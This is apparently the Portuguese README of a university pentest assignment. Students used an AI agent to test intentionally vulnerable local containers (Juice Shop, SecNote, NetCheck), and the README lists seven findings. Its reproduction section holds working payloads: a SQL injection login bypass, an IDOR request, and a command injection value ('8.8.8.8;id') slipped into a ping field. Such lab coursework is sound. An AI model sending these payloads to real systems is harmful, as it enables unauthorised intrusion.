# Trabalho Final — Segurança em Computação (2026/2)

Pentest documentado em ambiente de laboratório controlado, disciplina de **Segurança em Computação** (Prof. Rodolfo Villaça, UFES).

- **Grupo:** 2026130716
- **Integrantes:** Matheus Saick De Martin, Pedro Igor Gomes de Morais
- **Vídeo de apresentação:** [Google Drive](https://drive.google.com/file/d/14K6UppKxCxn_TEl9rHprHNmWCDhMEiOs/view?usp=sharing)

## O que é o trabalho

Atuar como equipe de testes de segurança sobre dois conjuntos de sistemas **propositalmente vulneráveis**, rodando em contêineres locais, **registrando evidências de cada tentativa** (deu certo ou não) e documentando os achados confirmados. O uso de agente de IA é permitido e recomendado, desde que declarado — e **toda afirmação do agente é tratada como hipótese e validada manualmente**.

Alvos:

| Sistema | Porta local | Origem | Mínimo exigido |
|---|---|---|---|
| OWASP Juice Shop | `127.0.0.1:3000` | imagem pública `bkimminich/juice-shop` | 2 vulnerabilidades, de categorias OWASP distintas |
| SecNote | `127.0.0.1:4000` | app do professor (sem guia público) | — |
| NetCheck | `127.0.0.1:4001` | app do professor (sem guia público) | 2 achados (SecNote + NetCheck) |

Os dados das apps do professor são individualizados pelo `GROUP_ID`.

## O que foi feito

Foram confirmados e validados manualmente **7 achados** em 3 categorias OWASP (A01, A03, A05):

| ID | Sistema | Achado | Severidade |
|---|---|---|---|
| JS-01 | Juice Shop | SQL Injection no login (`/rest/user/login`) com acesso admin | Crítica |
| JS-02 | Juice Shop | DOM XSS na barra de pesquisa | Média |
| JS-03 | Juice Shop | Ausência de cabeçalhos de segurança HTTP | Baixa |
| SN-01 | SecNote | SQL Injection na autenticação (`/api/login`) | Crítica |
| SN-02 | SecNote | Falta de autenticação + IDOR em `/api/notes` | Alta |
| NC-01 | NetCheck | OS Command Injection em `/api/ping` | Crítica |
| NC-02 | NetCheck | Exposição de info interna em `/api/status` | Média |

Detalhes completos (descrição, passos de reprodução, evidências, impacto, recomendação e vetor CVSS 3.1) no relatório.

Ferramentas: `curl`, Python 3.12 + `requests`, `nmap`, DevTools, Docker.
Agente: **CAI (Cybersecurity AI)** com o modelo **`qwen3.5:27b` local via Ollama**, telemetria desligada.

## Estrutura do repositório

```
.
├── relatorio_final_completo.md      # relatório completo (seções 1–6 preenchidas)
├── relatorio_final_completo.pdf     # relatório em PDF (versão de entrega)
├── ACHADOS_CRITICOS_CORRIGIR.md     # checklist de revisão do repositório (status dos ajustes)
├── prompts.md                       # prompts usados no agente, na íntegra
├── notes.txt                        # anotações de ambiente (Docker, Ollama, CAI)
├── partial_results.txt              # saídas parciais das sessões de teste
├── anexo/                           # pacote de anexos: evidências (.png) + logs do agente (.jsonl)
├── anexo.zip                        # os anexos compactados (versão de entrega)
├── imagens/                         # evidências (capturas de tela e trechos dos achados)
├── shs/                             # scripts de setup do ambiente (Docker, Ollama, Python 3.12)
└── segcomp2026-tf-main/             # kit de laboratório da disciplina
    ├── lab-kit/
    │   ├── docker-compose.yml       # sobe Juice Shop + SecNote + NetCheck
    │   ├── secnote/                 # app vulnerável (SQLi)
    │   ├── netcheck/                # app vulnerável (command injection)
    │   └── logs/                    # logs .jsonl das sessões do agente
    ├── result codes/                # scripts de teste/exploração, por alvo
    └── result logs/                 # logs brutos das sessões do agente
```

O relatório completo está disponível tanto em Markdown (`relatorio_final_completo.md`) quanto em PDF (`relatorio_final_completo.pdf`, gerado a partir do Markdown).

## Como subir o laboratório

> As portas são publicadas **apenas em `127.0.0.1`**. Não exponha os alvos na rede.

```bash
cd segcomp2026-tf-main/lab-kit
cp .env.example .env          # defina seu GROUP_ID
docker compose up -d --build  # sobe os três contêineres
# ... para resetar ao estado inicial:
docker compose down
```

## Reproduzir os achados (resumo)

```bash
# JS-01 / SN-01 — SQL Injection no login
curl -X POST http://127.0.0.1:4000/api/login -H 'Content-Type: application/json' \
  -d '{"username":"admin'\''--","password":"123"}'

# SN-02 — notas sem autenticação (IDOR)
curl http://127.0.0.1:4000/api/notes -H 'x-user-id: 3'

# NC-01 — OS command injection
curl -X POST http://127.0.0.1:4001/api/ping -H 'Content-Type: application/json' \
  -d '{"host":"8.8.8.8;id"}'

# NC-02 — endpoint de diagnóstico exposto
curl http://127.0.0.1:4001/api/status
```

## Aviso ético

Todos os alvos são **propositalmente vulneráveis** e usados **apenas em contêineres locais**, no ambiente do grupo, para fins didáticos. Testar qualquer outro sistema sem autorização expressa é ilegal (Art. 154-A do Código Penal). **Não exponha estes serviços na internet** e **nunca** coloque chaves de API em arquivos versionados, prints ou no vídeo.
